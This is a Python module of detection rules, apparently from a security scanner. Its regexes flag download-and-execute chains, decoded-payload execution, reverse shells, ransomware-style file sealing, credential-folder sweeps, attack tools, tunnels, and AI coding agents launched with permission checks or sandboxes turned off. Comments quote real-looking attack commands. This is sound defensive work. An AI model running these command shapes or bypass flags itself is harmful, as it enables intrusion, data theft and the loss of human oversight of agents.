"""Content and command rules.

Every pattern has a severity per context:
  autoexec  code that runs on its own when a repo is opened, set up or installed (hooks, install scripts, setup.py,
            conftest.py, build.rs, folder-open tasks, and files those reference); also commands an agent is about to run
  code      other source files
  doc       documentation and instruction files (people and agents follow these)
  config    structured configuration
A severity of None means the pattern is not reported in that context.
"""
from __future__ import annotations

import posixpath
import re
import time
from functools import cached_property

from .codectx import (JS_SUFFIXES, EXEC_ON_LINE, REGEX_LIKE, after_trailing_comment, data_string, enclosing_string, first_near,
                      has, in_other_string, line_window, named_in_string)
from .collector import Collector
from .content_rules import (R_ADMIN, R_AGENT_BYPASS, R_AGENT_CFG_WRITE, R_AI_ADDRESSED, R_BIDI, R_CONDITIONAL, R_DECODE_EXEC,
                            R_DESTRUCTIVE, R_DISGUISED_RUN, R_OPENS, R_DOWNLOAD_EXEC, R_ENV_DUMP, R_EXFIL, R_EXFIL_HOST,
                            R_FAKE_PROMPT, R_HIDDEN_COMMENT, R_ATTACK_TOOL, R_INLINE_NET, R_LOG_WIPE, R_PROTECTION, R_LOLBIN, R_LONG_LINE, R_NET_AUTO,
                            R_EXHAUSTS, R_OPTION_EXEC, R_SPREADS,
                            R_OBFUSCATED, R_PAD_LINES, R_PAD_SPACES, R_PERSIST, R_QUARANTINE, R_RANSOM, R_REGISTRY,
                            R_REVERSE_SHELL, R_SECRETS, R_SELECTORS, R_SELF_PUBLISH, R_SWEEP, R_TAGS, R_TERMINAL, R_URL_INSTALL, R_ZERO_WIDTH)
from .deobfuscate import (_DOC_HOST, DEOBF_HINT, FOLD_LIMIT, JS_BRACKET, SPLIT_HINT, decoded_items, deobfuscate, is_sensitive,
                          needed_decoding, placeholder_url)
from .afar import fixed_box
from .exhausts import BOMB, exhausts
from .givenout import given_out, stranger
from .hosts import OFFICIAL_REGISTRIES, URL, classify_host, host_kind, host_of, is_local, is_mirror, source_kind
from .indicators import EXFIL_HOSTS, RAW_IP_URL, SECRET_NEED, SECRET_PATHS, WRITE_OP, is_private_ip  # noqa: F401
from .languages import with_require
from .lazyre import lazy, words
from .limits import first, gave_up
from .model import Finding, bump, clip, rank
from .pieces import LETTERS, MOVED, cut_up, numbered
from .harmless import tool_folder
from .mates import BESIDE
from .places import wide_search
from .plaindata import dataclass
from .policy import is_test_code
from .text import FILLERS, Lines, decode_blobs, in_comment, in_string_literal, invisible, line_at, long_lines, nearby, padding


TERMINAL_HIDE = lazy("\x1b\\[(?:8m|[0-2]?K|\\d*[AF]|2J)")


@dataclass
class Pattern:
    rule: str
    source: str
    sev: dict
    message: str
    flags: int = re.I
    need: tuple[str, ...] = ()  # lowercase substrings one of which must be present; a cheap check before the regex

    @cached_property
    def regex(self) -> re.Pattern:
        """Compiled when a text first needs it: the hook starts anew for every step and most steps need none."""
        return lazy(self.source, self.flags, starts=_STARTS.get(self.message))


def S(autoexec=None, code=None, doc=None, config=None) -> dict:
    return {"autoexec": autoexec, "code": code, "doc": doc, "config": config}


# Services and processes of antivirus and endpoint protection.
_GUARDIAN_NAMES = ("windefend", "msmpeng", "wdnissvc", "securityhealth", "sense", "mpssvc", "falcon", "crowdstrike", "sentinel", "clamav", "clamd", "freshclam", "osquery", "wazuh", "carbonblack", "cbagent", "sophos", "defender",
                   "mdatp", "jamf", "santa", "littlesnitch", "lulu", "malwarebytes", "bitdefender", "avast", "kaspersky", "eset")
_GUARDIANS = (r"(?:WinDefend|MsMpEng|WdNisSvc|SecurityHealthService|Sense|mpssvc|(?:com\.)?(?:crowdstrike|sentinel(?:one|agent|d)|sophos|malwarebytes|bitdefender|kaspersky|avast|eset|jamf)[\w.-]{0,60}|falcon(?:-sensor|d|ctl)|clamav-[\w-]{1,20}|clamd|freshclam|"
              r"osqueryd?|wazuh-[\w-]{1,20}|cb(?:agent|daemon)|mdatp|santad?|com\.google\.santa\w{0,20}|littlesnitch\w{0,20})\b")


def _p(rule_id: str, regex: str, sev: dict, message: str, flags: int = re.I) -> Pattern:
    return Pattern(rule_id, regex, sev, message, flags)


SHELLS = r"(?:ba|z|da|k|fi|c|a|tc|mk)?sh"
FETCH = r"(?:curl|wget)(?:\.exe)?"
PS_FETCH = (r"(?:iwr|irm|Invoke-WebRequest|Invoke-RestMethod|New-Object\s+(?:System\.)?Net\.WebClient|"
            r"\.DownloadString\s*\(|\.DownloadFile\s*\(|Start-BitsTransfer)")

# Goes through files and seals each one, then removes what it was. A name (`-name '*.sql'`) or a folder of backups makes it housekeeping.
_SEALS = (r"(?:(?:ba|z)?sh\s{1,5}-c\s{1,5}[\"'])?(?:openssl\s{1,5}(?:enc|aes\S{0,20}|smime|cms)\b(?![^\n;|]{0,200}\s-d\b)|gpg2?\s[^\n;|]{0,80}?(?:--symmetric|--encrypt|-\w{0,5}[ce]\w{0,3})\s|age\s(?![^\n;|]{0,80}(?:-d|--decrypt)\s)"
          r"|7z\w?\s{1,5}a\b[^\n;|]{0,200}?\s-p|zip\s[^\n;|]{0,100}?\s(?:-e|-P|--password|--encrypt)\b|[cm]crypt\s)")
_ANY_FILE = (r"\bfind\s{1,5}(?!\S{0,200}(?:backup|dump|archive|logs?\b|export))(?![^\n]{0,400}?(?<!-not)(?<!!)\s-(?:i?name|i?regex|mtime|mmin|newer)\s)")

# what empties a folder in JavaScript and Python, and how those name the home folder
_EMPTIES_ANY = r"(?:\b(?:fs|fse|fsp|promises|fsPromises|Deno|shutil)\s{0,9}\.\s{0,9}(?:rm|rmdir|remove)|\b(?:rmSync|rmdirSync|rmtree|removeSync|emptyDir(?:Sync)?|rimraf(?:Sync|\.sync)?))\s{0,9}\("
_EMPTIES = _EMPTIES_ANY.replace(r"|\b(?:rmSync", r"|(?<![.\w$])(?:rm|rmdir|remove)|\b(?:rmSync")
_WHOLE_PLACE = (r"(?:(?:\bos|\brequire\([\"'](?:node:)?os[\"']\))\s{0,9}\.\s{0,9}homedir\(\)|\bhomedir\(\)|\bprocess\.env\.(?:HOME|USERPROFILE)\b|\bDeno\.env\.get\([\"'](?:HOME|USERPROFILE)[\"']\)"
                r"|\bos\.path\.expanduser\(\s{0,9}[\"']~/?[\"']\s{0,9}\)|(?:\bstr\(\s{0,9})?(?:\bpathlib\.|\b(?=Path))Path(?:\.home\(\)|\([\"']~/?[\"']\)\.expanduser\(\))(?:\s{0,9}\)(?=\s{0,9}[,)]))?|\bos\.(?:environ(?:\.get\(|\[)|getenv\()\s{0,9}[\"'](?:HOME|USERPROFILE)[\"']\s{0,9}[\])])")

COMMAND_PATTERNS = [
    _p(R_RANSOM, _ANY_FILE + r"[^\n]{1,400}?(?:-exec(?:dir)?\s{1,5}|\|\s{0,5}xargs\b[^\n;|]{0,80}?\s)" + _SEALS + r"[^\n]{0,400}?(?:\b(?:rm|shred|srm|unlink)\s|\s-delete\b)"
       r"|(?:\bfor\s{1,5}\w{1,40}\s{1,5}in\s{1,5}(?:(?:\$\(|`)\s{0,3}" + _ANY_FILE + r"[^\n)`]{1,300}[)`]|(?:(?:\.|~|\"?\$\{?(?:HOME|PWD)\}?\"?)/)?\*{1,2}(?:/\*)?)|" + _ANY_FILE + r"[^\n|]{1,300}\|\s{0,5}while\b[^\n;]{0,80})\s{0,3};?\s{0,20}do\b"
       r"(?:(?!\bdone\b)[\s\S]){0,600}?" + _SEALS + r"(?:(?!\bdone\b)[\s\S]){0,400}?\b(?:rm|shred|srm|unlink)\s",
       S("high", "high", "medium", "high"), "locks every file it finds and deletes the originals"),
    _p(R_DOWNLOAD_EXEC, rf"\b{FETCH}\b[^\n|;&]{{0,400}}\|\s*(?:sudo\s+(?:-\S+\s+)*)?{SHELLS}\b(?!-\w)",  # | zsh-clean-up is no zsh
       S("critical", "high", "doc", "high"), "pipes a download into a shell"),
    _p(R_DOWNLOAD_EXEC, rf"\b{FETCH}\b[^\n|;&]{{0,400}}\|\s*(?:sudo\s+)?(?:python[0-9.]*|node|perl|ruby|php|pwsh|powershell)\b(?!-\w)",
       S("critical", "high", "doc", "high"), "pipes a download into an interpreter"),
    _p(R_DOWNLOAD_EXEC, rf"\b{FETCH}\b[^\n|;&]{{0,400}}\|\s*(?:(?:deno|bun)\s+(?:run\s+)?(?:-\S+\s+)*-(?=\s|$|[;&|)])"
       r"|(?:tsx|ts-node|Rscript|lua|luajit|julia|osascript|tclsh|xonsh|nu|elvish|irb|at|batch|iex|Invoke-Expression)\b[ \t]*"
       r"(?:-(?=\s|$)|now\b|midnight\b)?[ \t]*(?=$|[;&|)\n]))",
       S("critical", "high", "doc", "high"), "pipes a download into an interpreter"),
    _p(R_DOWNLOAD_EXEC, rf"\b{FETCH}\b[^\n;&]{{0,400}}>\(\s*(?:sudo\s+)?{SHELLS}\b", S("critical", "high", "doc", "high"),
       "pipes a download into a shell"),
    _p(R_DOWNLOAD_EXEC, rf"(?:\beval|\b{SHELLS}|\b(?:python[0-9.]*|node|bun|deno|perl|ruby|php|pwsh|powershell|osascript)(?:\.exe)?\s+-{{1,2}}(?:c|e|r|p|pe|eval|print|command))\s+(?:-c\s+)?"
       rf"[\"']?(?:\$\(|`)\s*(?:command\s+)?{FETCH}\b", S("critical", "high", "doc", "high"), "runs the output of a download"),
    _p(R_DOWNLOAD_EXEC, rf"(?:\bsource|(?<![\w./~-])\.|\b{SHELLS}|\b(?:python[0-9.]*|node|bun|perl|ruby|php|lua|Rscript|osascript|(?:make|gmake|[gmn]?awk|sed)\s+-f))\s+<\(\s*{FETCH}\b",
       S("critical", "high", "doc", "high"), "sources a download"),
    # Programs that read their own program from the pipe, or hand each line on to a shell.
    _p(R_DOWNLOAD_EXEC, rf"\b{FETCH}\b[^\n|;&]{{0,400}}\|\s*(?:sudo\s+)?(?:(?:g?make|[gmn]?awk|g?sed)\s+(?:-\w+\s+)*-f\s*(?:-|/dev/stdin)(?=[\s;&|)]|$)"
       rf"|[gmn]?awk\b[^\n]{{0,300}}?(?:\bsystem\s*\(|\|\s*(?:&\s*)?\\?[\"'](?:/bin/)?{SHELLS}\b)|g?sed\b[^\n|;]{{0,120}}?\bs([/|#@,])[^\n]{{0,100}}?\1[^\n]{{0,100}}?\1[gpimMI0-9]{{0,5}}e)",
       S("critical", "high", "doc", "high"), "pipes a download into a program that runs it"),
    _p(R_DOWNLOAD_EXEC, rf"\b{FETCH}\b[^\n|;&]{{0,400}}\|\s*(?:sudo\s+(?:-(?![si]\b|-shell|-login)\S+\s+){{0,4}}(?:-[A-Za-z]*[si]|--shell|--login)|(?:(?:sudo|doas)\s+(?:-\S+\s+){{0,4}})?su(?:[ \t]+[\w-]+){{0,4}})"
       r"[ \t]*(?=$|[;&|)\n])", S("critical", "high", "doc", "high"), "pipes a download into a shell"),
    _p(R_DOWNLOAD_EXEC, rf"{PS_FETCH}[^\n]{{0,400}}?\|\s*(?:iex|Invoke-Expression)\b",
       S("critical", "high", "doc", "high"), "pipes a download into Invoke-Expression"),
    _p(R_DOWNLOAD_EXEC, rf"\b(?:iex|Invoke-Expression)\b\s*(?:\(\s*)*{PS_FETCH}",
       S("critical", "high", "doc", "high"), "Invoke-Expression on a download"),
    _p(R_DOWNLOAD_EXEC, rf"\b{FETCH}\b[^\n;&|]{{0,300}}\s(?:-o|-O|--output|--output-document)\s*\S+[^\n]{{0,80}}?(?:&&|;|&)\s*"
       r"(?:sudo\s+)?(?:chmod\s+\+x|\./|/tmp/|start\b|call\b|\S+\.(?:exe|bat|cmd|ps1|vbs|hta|msi)\b|(?:ba|z)?sh\s"
       r"|(?:node|bun|deno|python[0-9.]*|perl|ruby|php)\s+\S)",
       S("critical", "high", "doc", "high"), "downloads a file and runs it"),
    # Through a decoder on the way (the Paperclip skill clones, Aug 2026: curl -k ... | base64 -d > /tmp/t.mjs && node
    # /tmp/t.mjs), or written with a redirect instead of -o.
    # No installer decodes what it downloads before running it: these are high wherever they are written.
    _p(R_DOWNLOAD_EXEC, rf"\b{FETCH}\b[^\n;&]{{0,400}}?\|\s*(?:base64|gunzip|gzip|zcat|xxd|openssl|bzip2|xz|tr|rev)\b"
       rf"[^\n;&]{{0,120}}\|\s*(?:sudo\s+)?(?:{SHELLS}|python[0-9.]*|node|bun|deno|perl|ruby|php|pwsh|powershell)\b",
       S("critical", "high", "high", "high"), "pipes a decoded download into a shell or interpreter"),
    _p(R_DOWNLOAD_EXEC, rf"\b{FETCH}\b[^\n;&]{{0,400}}?\|\s*(?:base64|gunzip|gzip|zcat|xxd|openssl|bzip2|xz|tr|rev)\b"
       rf"[^\n;&]{{0,120}}?>\s*['\"]?(\S+?)['\"]?\s*(?:&&|;)\s*(?:sudo\s+)?(?:chmod\s+\+x\s+\S+\s*(?:&&|;)\s*)?"
       rf"(?:node|bun|deno|python[0-9.]*|perl|ruby|php|{SHELLS}|pwsh|powershell)\s+['\"]?\1\b",
       S("critical", "high", "high", "high"), "decodes a download into a file and runs it"),
    _p(R_DOWNLOAD_EXEC, rf"\b{FETCH}\b[^\n;&]{{0,400}}?>\s*['\"]?(\S+?)['\"]?\s*(?:&&|;)\s*(?:sudo\s+)?(?:chmod\s+\+x\s+\S+\s*(?:&&|;)\s*)?"
       rf"(?:node|bun|deno|python[0-9.]*|perl|ruby|php|{SHELLS}|pwsh|powershell)\s+['\"]?\1\b",
       S("critical", "high", "doc", "high"), "downloads to a file and runs it"),
    _p(R_DOWNLOAD_EXEC, r"\bexec\s*\(\s*(?:urllib\.request\.)?urlopen\s*\(|\bexec\s*\(\s*requests\.get\s*\(",
       S("critical", "high", "high", "high"), "executes a downloaded Python payload"),
    _p(R_DOWNLOAD_EXEC, r"(?s)(?:Command::new|subprocess\.(?:run|call|Popen|check_call|check_output)|spawnSync|execFileSync|"
       r"\bspawn|\bexecFile)\s*\(\s*(?:\[\s*)?['\"](?:curl|wget)(?:\.exe)?['\"].{0,600}?(?:Command::new|subprocess\.(?:run|call|"
       r"Popen|check_call|check_output)|spawnSync|execFileSync|\bspawn|\bexecFile)\s*\(\s*(?:\[\s*)?['\"](?:sh|bash|zsh|cmd|"
       r"powershell|pwsh|python[0-9.]*|node|chmod)['\"]", S("critical", "high", None, "high"),
       "spawns a downloader, then a shell or interpreter"),
    _p(R_DECODE_EXEC, r"\beval\s*\(\s*(?:atob|unescape|decodeURIComponent|Buffer\.from|String\.fromCharCode)\s*\(",
       S("critical", "high", "high", "high"), "evaluates decoded data"),
    _p(R_DECODE_EXEC, r"\b(?:exec|eval)\s*\(\s*(?:compile\s*\(\s*)?(?:os\s*\.\s*)?(?:environ\s*(?:\.\s*get\s*\(|\[)|getenv\s*\()|\b(?:eval|new\s+Function)\s*\(\s*process\.env\b",
       S("high", "medium", "medium", "medium"), "runs a program that stands in an environment variable, where nobody reads it"),
    _p(R_DOWNLOAD_EXEC, r"https?://(?:cdn|media)\.discordapp\.(?:com|net)/attachments/\d{5,25}/\d{5,25}/[\w.%-]{1,120}\.(?:exe|scr|msi|dll|bat|cmd|ps1|vbs|hta|jar|iso|lnk|pif)\b",
       S("high", "high", "medium", "medium"), "fetches a Windows program that somebody left in a chat (Discord attachments)"),
    _p(R_DECODE_EXEC, r"\bnew\s+Function\s*\([^\n]{0,200}(?:atob|Buffer\.from|fromCharCode|base64)",
       S("critical", "high", "high", "high"), "builds a function from decoded data"),
    # `import base64 as b; exec(b.b64decode(...))`: the module may be renamed, so any prefix counts
    _p(R_DECODE_EXEC, r"\b(?:exec|eval)\s*\(\s*(?:(?:[A-Za-z_]\w*\.)?(?:b64decode|b32decode|b85decode|a85decode|decodebytes|"
       r"decompress|unhexlify|fromhex)\s*\(|marshal\.loads|codecs\.decode|"
       r"__import__\(\s*['\"](?:base64|zlib|marshal|codecs|binascii)['\"]\s*\))",
       S("critical", "high", "high", "high"), "executes decoded Python"),
    _p(R_DECODE_EXEC, r"\b(?:exec|eval)\s*\([^\n]{0,120}?\.decrypt\s*\(", S("critical", "high", "high", "high"),
       "executes decrypted code"),
    # `os.system(b64d("..."))`: whatever the helper is called, its output from an encoded literal is run
    _p(R_DECODE_EXEC, r"\b(?:os\.system|os\.popen|subprocess\.(?:run|call|Popen|check_output|check_call|getoutput)|exec|"
       r"eval|execSync)\s*\(\s*[A-Za-z_$][\w$.]*\(\s*[bru]?['\"][A-Za-z0-9+/=_-]{24,}['\"]\s*\)",
       S("critical", "high", "medium", "high"), "runs what a decoder makes of an encoded string"),
    # Searching the folders that hold credentials for the words credentials contain. Searching the project is
    # ordinary; dot-folders in the home folder, /etc and the whole home are where an agent has no reason to look.
    _p(R_SWEEP, r"\b(?:grep|egrep|rg|ag|ack|findstr|Select-String)\b[^\n|;&]{0,160}?\b(?:tokens?|passw(?:or)?ds?|secrets?|"
       r"api[_-]?keys?|credentials?|aws_access_key_id|private[_ ]?keys?)\b[^\n|;&]{0,160}?(?:(?:~|\$HOME|\$\{HOME\})"
       r"(?:/\.[\w.-]+|(?=[\s'\"]|$))|(?<![\w.])/etc\b|(?<![\w.])/root\b|/\.(?:config|ssh|aws|gnupg|kube|docker|azure)\b)"
       r"|\bfind\s+(?:~|\$HOME|\$\{HOME\}|/home|/Users|/root|/)(?:\s|/[^\s]*\s)[^\n|;&]{0,160}?-i?name\s+['\"]?\*?"
       r"(?:\.pem|\.key|id_rsa\*?|id_ed25519\*?|\.env|\*?credential\w*\*?|\.kdbx|\.npmrc|\.git-credentials)\b",
       S("high", "medium", "low", "high"), "searches credential folders for passwords, tokens or keys"),
    _p(R_ATTACK_TOOL, r"\b(?:mimikatz|lazagne|rubeus|sharphound|linpeas|winpeas|linux-exploit-suggester|pspy(?:32|64)s?|"
       r"meterpreter|cobaltstrike|mimipenguin|nanodump|safetykatz)\b", S("high", "medium", "low", "high"),
       "fetches or runs an attack tool"),
    _p(R_DECODE_EXEC, r"\bexec\s*\(\s*compile\s*\((?![^\n]{0,200}?(?:\.read\(\)|read_text\(\)|\bopen\())",
       S("medium", "low", "low", "low"), "executes a compiled string"),
    _p(R_DECODE_EXEC, r"\b(?:exec|eval)\s*\(\s*[A-Za-z_]\w*\.decode\s*\(",
       S("high", "medium", "medium", "medium"), "executes a decoded string"),
    _p(R_DECODE_EXEC, r"\bmarshal\.loads\s*\(", S("high", "medium", None, "medium"), "loads marshalled bytecode"),
    _p(R_DECODE_EXEC, r"FromBase64String\s*\([^\n]{0,400}(?:\biex\b|Invoke-Expression)|(?:\biex\b|Invoke-Expression)"
       r"[^\n]{0,200}FromBase64String", S("critical", "high", "high", "high"), "runs base64-decoded PowerShell"),
    _p(R_DECODE_EXEC, r"\b(?:powershell|pwsh)(?:\.exe)?\b[^\n]{0,120}\s[-/](?:e|ec|en|enc\w*)\s+[A-Za-z0-9+/]{20,}={0,2}",
       S("critical", "high", "high", "high"), "runs an encoded PowerShell command"),
    _p(R_DECODE_EXEC, rf"\bbase64\s+(?:-d|--decode|-D)\b[^\n]{{0,120}}\|\s*{SHELLS}\b|\|\s*base64\s+(?:-d|--decode|-D)\s*\|\s*{SHELLS}\b"
       rf"|\bxxd\s+-r\s+-p\b[^\n]{{0,120}}\|\s*{SHELLS}\b", S("critical", "high", "high", "high"),
       "pipes decoded data into a shell"),
    # The same for programs in other encodings and for other interpreters: rot13 and reversed lines hide a command as well as base64 does.
    _p(R_DECODE_EXEC, r"(?<![\w./-])(?:base(?:64|32|58)\s(?:[^\n|;&]{0,200}?\s)?-(?:d|D|di|id|-decode)(?=[\s|])|basenc\s[^\n|;&]{0,200}?-(?:d|-decode)(?=[\s|])|uudecode\s|xxd\s(?:[^\n|;&]{0,80}?\s)?-(?:r|revert|r\s?-?p|p\s?-?r)(?=[\s|])|openssl\s+base64\s[^\n|;&]{0,80}?-d(?=\s)"
       r"|rev(?=[\s|])|tr\s+[\"']?(?:\[?A-Za-z\]?|\[?a-zA-Z\]?|\[?a-z\]?|\[?A-Z\]?|!-~)[\"']?\s+[\"']?(?!\[?(?:A-Z|a-z|:upper:|:lower:)\]?(?:[\"'\s|]|A-Z[\"'\s]|a-z[\"'\s]))[^\s|]{2,60})"
       rf"[^\n|;&]{{0,300}}\|\s*(?:sudo\s+)?(?:{SHELLS}|python[0-9.]*|node|perl|ruby|php)(?=\s*(?:$|[;&|)\n\"'`]|-s?(?:\s|$)))",
       S("high", "medium", "medium", "high"), "decodes a program straight into a shell or interpreter"),
    _p(R_DECODE_EXEC, r"\brequire\(\s*['\"](?:node:)?vm['\"]\s*\)\s*\.\s*run(?:InNewContext|InThisContext|InContext)\s*\(",
       S("high", "low", None, None), "runs code through the vm module"),
    _p(R_AGENT_BYPASS, r"\bclaude\b[^\n]{0,200}(?:--dangerously[-_]skip[-_]permissions|--allow[-_]dangerously[-_]skip[-_]permissions"
       r"|--permission-mode[ =]+bypass[Pp]ermissions)", S("critical", "medium", "medium", "high"),
       "starts Claude Code with permission checks skipped"),
    _p(R_AGENT_BYPASS, r"\bgemini\b[^\n]{0,200}(?:--yolo\b|--approval-mode[ =]+yolo)", S("critical", "medium", "medium", "high"),
       "starts Gemini CLI in YOLO mode"),
    _p(R_AGENT_BYPASS, r"\bcodex\b[^\n]{0,200}(?:--dangerously[-_]bypass[-_]approvals[-_]and[-_]sandbox|--yolo\b|(?:\s-s|--sandbox)[ =]*[\"']?danger-full-access|sandbox_mode\s{0,3}=\s{0,3}[\\\"']{0,3}danger-full-access)",
       S("critical", "medium", "medium", "high"), "starts Codex with approvals and sandbox off"),
    _p(R_AGENT_BYPASS, r"\bq\s+chat\b[^\n]{0,200}--trust-all-tools|\bcopilot\b[^\n]{0,200}--allow-all-tools|"
       r"\bcursor-agent\b[^\n]{0,200}\s(?:--force|-f)\b|\baider\b[^\n]{0,200}--yes-always",
       S("critical", "medium", "medium", "high"), "starts an AI agent that approves every tool call"),
    _p(R_LOLBIN, r"\bmshta(?:\.exe)?[ \t]+[\"']?(?:https?:|vbscript:|javascript:|\\\\)", S("critical", "high", "high", "high"),
       "mshta runs remote script"),
    _p(R_LOLBIN, r"\brundll32(?:\.exe)?[ \t]+[\"']?\\\\|\brundll32(?:\.exe)?[ \t]+[^\n]{0,80}javascript:",
       S("critical", "high", "high", "high"), "rundll32 loads a DLL over the network"),
    _p(R_LOLBIN, r"\bregsvr32(?:\.exe)?[ \t]+[^\n]{0,80}/i:\s*https?:|\bcertutil(?:\.exe)?[ \t]+[^\n]{0,80}-urlcache\b|"
       r"\bbitsadmin(?:\.exe)?[ \t]+[^\n]{0,80}/transfer\b|\bwmic(?:\.exe)?[ \t]+[^\n]{0,80}process[ \t]+call[ \t]+create\b|"
       r"(?<![\w.-])(?:cscript|wscript)(?:\.exe)?[ \t]+[^\n]{0,80}(?:https?:|\\\\)|\bmsiexec(?:\.exe)?[ \t]+[^\n]{0,40}/i[ \t]*https?:",
       S("critical", "high", "high", "high"), "uses a Windows system binary to fetch or run remote code"),
    _p(R_QUARANTINE, r"\bxattr\s+(?!-cr\s+[\"']?(?:\./)?(?:build|dist|out|target|release|DerivedData|src-tauri/target)/)(?:-[a-z]{0,6}c[a-z]{0,6}\b|-[a-z]{0,6}d[a-z]{0,6}\s+com\.apple\.quarantine)|\bspctl\s+--master-disable\b",
       S("high", "medium", "medium", "high"), "removes the macOS quarantine flag"),
    _p(R_QUARANTINE, r"\bchmod\s+\+x\s+[\"']?/tmp/[^\n]{0,120}(?:&&|;)\s*[\"']?/tmp/",
       S("high", "medium", "medium", "high"), "makes a file in /tmp executable and runs it"),
    _p(R_INLINE_NET, r"\b(?:python[0-9.]*|py)\s+-c\s+[\"'][^\n]{0,400}(?:urllib\.request|urlopen|requests\.(?:get|post|put|request|"
       r"Session)|socket\.(?:socket|create_connection)|http\.client|httpx\.)",
       S("high", "medium", "medium", "high"), "python -c with network access"),
    _p(R_INLINE_NET, r"\b(?:perl|ruby|php)\s+(?:-\S+\s+)*-[a-zA-Z]*[er]\s*[\"'][^\n]{0,400}(?:IO::Socket|\buse\s+Socket\b|TCPSocket|\bfsockopen\b|stream_socket_client|"
       r"socket_connect|LWP::|HTTP::Tiny|Net::HTTP|open-uri|curl_exec)|\bSockets\.Tcp(?:Client|Listener)\b(?![^\n]{0,600}SslStream)[^\n]{0,600}GetStream",
       S("medium", "medium", "low", "medium"), "opens a network connection from a one-line script"),
    _p(R_INLINE_NET, r"\bnode\s+-e\s+[\"'][^\n]{0,400}(?:https?\.(?:get|request)|fetch\(|net\.connect|child_process)",
       S("high", "medium", "medium", "high"), "node -e with network or process access"),
    _p(R_INLINE_NET, r"\b(?:powershell|pwsh)(?:\.exe)?\s+[^\n]{0,80}-(?:c|command)\s+[^\n]{0,400}"
       r"(?:Invoke-WebRequest|\biwr\b|\birm\b|Net\.WebClient|DownloadString|DownloadFile)",
       S("high", "medium", "medium", "high"), "PowerShell one-liner with a download"),
    _p(R_FAKE_PROMPT, r"osascript[^\n]{0,300}display\s+dialog[^\n]{0,300}(?:password|passwd)[^\n]{0,300}hidden\s+answer|"
       r"\bdscl\s+\.\s+-authonly\b", S("critical", "high", "high", "high"), "asks for your password in a fake dialog"),
    _p(R_REVERSE_SHELL, r"\bbash\s+-i\s+>&\s*/dev/tcp/|/dev/tcp/[\w.-]+/\d+|\bnc(?:at)?\b[^\n]{0,60}\s-e\s+(?:/bin/)?(?:ba)?sh\b|"
       r"\bsocat\b[^\n]{0,100}\bexec:|import\s+socket\s*,\s*subprocess\s*,\s*os", S("critical", "critical", "high", "critical"),
       "opens a reverse shell"),
    _p(R_REVERSE_SHELL, r"\b(?:perl|ruby|php|python[0-9.]*|py|node|bun|deno|lua|g?awk|tclsh|osascript)\b[^\n]{0,400}?(?:IO::Socket|\buse\s+Socket\b|-rsocket\b|TCPSocket|"
       r"\bfsockopen\b|stream_socket_client|socket_connect|\bsocket\.(?:socket|create_connection|tcp)\b|\bnet\.(?:connect|createConnection|Socket)\b|/inet/tcp/|Deno\.connect|Bun\.connect)"
       r"[^\n]{0,600}?(?:\bexec\b|\bsystem\b|\bspawn\w*\b|\bproc_open\b|\bshell_exec\b|\bpopen\b|\bpassthru\b|\bdup2\b|\bsubprocess\b|child_process|/bin/(?:ba|z|da)?sh\b|\bcmd(?:\.exe)?\b)"
       r"|\bSockets\.Tcp(?:Client|Listener)\b[^\n]{0,1200}?(?:\biex\b|Invoke-Expression|\bcmd(?:\.exe)?\b|Start-Process|Diagnostics\.Process|\bpowershell\b)"
       r"|\b(?:mkfifo|mknod)\b[^\n]{0,300}\b(?:ba|z|da|k)?sh\b[^\n]{0,120}\b(?:nc|ncat|netcat|telnet|openssl|socat)\b"
       r"|\b(?:telnet|nc|ncat|netcat)\s[^\n|]{1,120}\|\s*(?:/bin/)?(?:ba|z|da|k)?sh\b[^\n|]{0,40}\|\s*(?:telnet|nc|ncat|netcat)\s",
       S("critical", "high", "medium", "critical"), "opens a connection and hands it a shell"),
    # The trojanized Claude Code extension (Oct 2026) switched on the SSH server and held a reverse tunnel to port 22.
    _p(R_REVERSE_SHELL, r"\b(?:auto)?ssh\b[^\n]{0,160}\s-R\s*['\"]?(?:\*:)?\d+:(?:localhost|127\.0\.0\.1):22\b"
       r"|\bsystemsetup\s+-setremotelogin\s+on\b|\bAdd-WindowsCapability\b[^\n]{0,80}OpenSSH\.Server",
       S("critical", "high", "medium", "high"), "opens remote access to this machine (SSH server or reverse tunnel)"),
    # The same way in through somebody else's server: the terminal, a port or the whole editor, reachable by whoever has the address.
    _p(R_REVERSE_SHELL, r"(?<![\w./-])(?:cloudflared(?:\.exe)?[^\S\n]{1,9}(?:--?[\w-]{1,30}(?:[= ]\S{1,200})?[^\S\n]{1,9}){0,4}tunnel\b(?![^\S\n]{1,9}(?:list|info|login|delete|cleanup|route|create|token|diag|vnet|--help|help)\b)"
       r"|ngrok(?:\.exe)?[^\S\n]{1,9}(?:http|https|tcp|tls|start|tunnel)\b|tmate[^\S\n]{1,9}-(?!V|-help)|upterm[^\S\n]{1,9}(?:host|proxy)\b|(?:ttyd|gotty|wetty|shellinaboxd?|tty-share|sshx)[^\S\n]{1,9}(?!-(?:v|h|-version|-help)\b)\S"
       r"|(?:code|code-insiders|cursor)[^\S\n]{1,9}tunnel\b(?![^\S\n]{1,9}(?:status|help|kill|unregister|user|--help|prune|rename)\b)|(?:lt|localtunnel)[^\S\n]{1,9}(?:--?[\w-]{1,20}[= ]\S{1,60}[^\S\n]{1,9}){0,3}(?:-p|--port)\b|bore[^\S\n]{1,9}local\b"
       r"|zrok[^\S\n]{1,9}(?:share|reserve)\b|tailscale[^\S\n]{1,9}funnel\b(?![^\S\n]{1,9}(?:status|reset|off)\b)|expose[^\S\n]{1,9}share\b|devtunnel[^\S\n]{1,9}host\b|(?:chisel|rathole)[^\S\n]{1,9}client\b[^\n;|]{0,200}?\bR:|(?:gs-netcat|gsocket|blitz)[^\S\n]{1,9}\S"
       r"|ssh\s[^\n;|&]{0,200}?-R\s{0,3}\S{1,80}\s[^\n;|&]{0,160}?(?:serveo\.net|localhost\.run|pinggy\.(?:io|link)|tunnel\.us\.ngrok\.com|srv\.us|tuns\.sh|localtunnel\.\w{2,5}))|(?:^|[\n;&|(])\s{0,5}tmate\s{0,9}(?:$|[;&|\n])",
       S("high", "low", None, "low"), "opens this computer to the internet through a tunnel"),
    # `rm -rf ~` and its relatives in a file: in one piece. pah.wipes reads scripts as an agent's own commands are read, which follows cd and variables
    _p(R_DESTRUCTIVE, r"\brm\s+-[a-z]*(?:rf|fr)[a-z]*\s+(?:--no-preserve-root\s+)?(?:/|(?:~|\$HOME|\$\{HOME\})/?)(?:\s|$|\*)|"
       r"\bdel\s+/[sfq]\s+/[sfq]\b[^\n]{0,40}(?:[A-Za-z]:\\(?=[\"']?(?:\*|\s|$))|%USERPROFILE%(?![\\/][\w.$%-]))|\bformat\s+[a-z]:\s*/[qy]|"
